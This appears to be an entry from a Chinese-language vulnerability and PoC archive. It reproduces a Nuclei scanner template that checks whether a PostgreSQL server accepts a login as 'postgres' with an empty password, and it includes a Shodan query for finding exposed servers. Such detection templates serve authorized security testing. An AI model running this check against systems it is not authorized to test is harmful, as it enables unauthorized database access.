---
title: 'pgsql-empty-password: Postgresql Empty Password - Detect'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: Postgresql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/misconfiguration/pgsql/pgsql-empty-password.yaml
biupoc_url: https://poc.biu.life/ti/D3Jtw0cs9x0C2W3DU3Fatx4NB8aEA_zcRDILn4WEV1ve0seC8H33LgS9t6dgo5BZCi7Ikvt6HpL4frOXM9CeO4zUpgNvfHo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/misconfiguration/pgsql/pgsql-empty-password.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://www.tenable.com/plugins/nessus/104031
- https://www.scribd.com/document/750003702/nykaa
- https://www.postgresql.org/message-id/E1deihQ-00035R-5S%40gemulon.postgresql.org
- https://dba.stackexchange.com/questions/31234/postgresql-using-password-md5-authentication-with-empty-password
---

# pgsql-empty-password: Postgresql Empty Password - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D3Jtw0cs9x0C2W3DU3Fatx4NB8aEA_zcRDILn4WEV1ve0seC8H33LgS9t6dgo5BZCi7Ikvt6HpL4frOXM9CeO4zUpgNvfHo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Postgresql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Postgresql has a flaw that allows the attacker to login with empty password.

## PoC

```yaml
id: pgsql-empty-password

info:
  name: Postgresql Empty Password - Detect
  author: pussycat0x
  severity: critical
  description: |
    Postgresql has a flaw that allows the attacker to login with empty password.
  reference:
    - https://www.tenable.com/plugins/nessus/104031
  metadata:
    verified: true
    max-request: 1
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,authenticated,vuln

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      const connected = client.Connect(Host, Port, User, Pass);
      connected;

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "postgres"
      Pass: ""

    matchers:
      - type: dsl
        dsl:
          - "success == true"
          - "response == true"
        condition: and
# digest: 4a0a00473045022100eb4e5630fcda14245b9ce01668fa4f76108fd21b6abeb1457233c89c6f5fdf740220674e56e64d0ad9e1ae06439c2c7fff41453084cd6b813cd7c71389bfbf4461ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-empty-password-postgresql-empty-password-detect.yaml`](../../pocs/2025/2025_pgsql-empty-password-postgresql-empty-password-detect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/misconfiguration/pgsql/pgsql-empty-password.yaml
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://www.tenable.com/plugins/nessus/104031
- https://www.scribd.com/document/750003702/nykaa
- https://www.postgresql.org/message-id/E1deihQ-00035R-5S%40gemulon.postgresql.org
- https://dba.stackexchange.com/questions/31234/postgresql-using-password-md5-authentication-with-empty-password
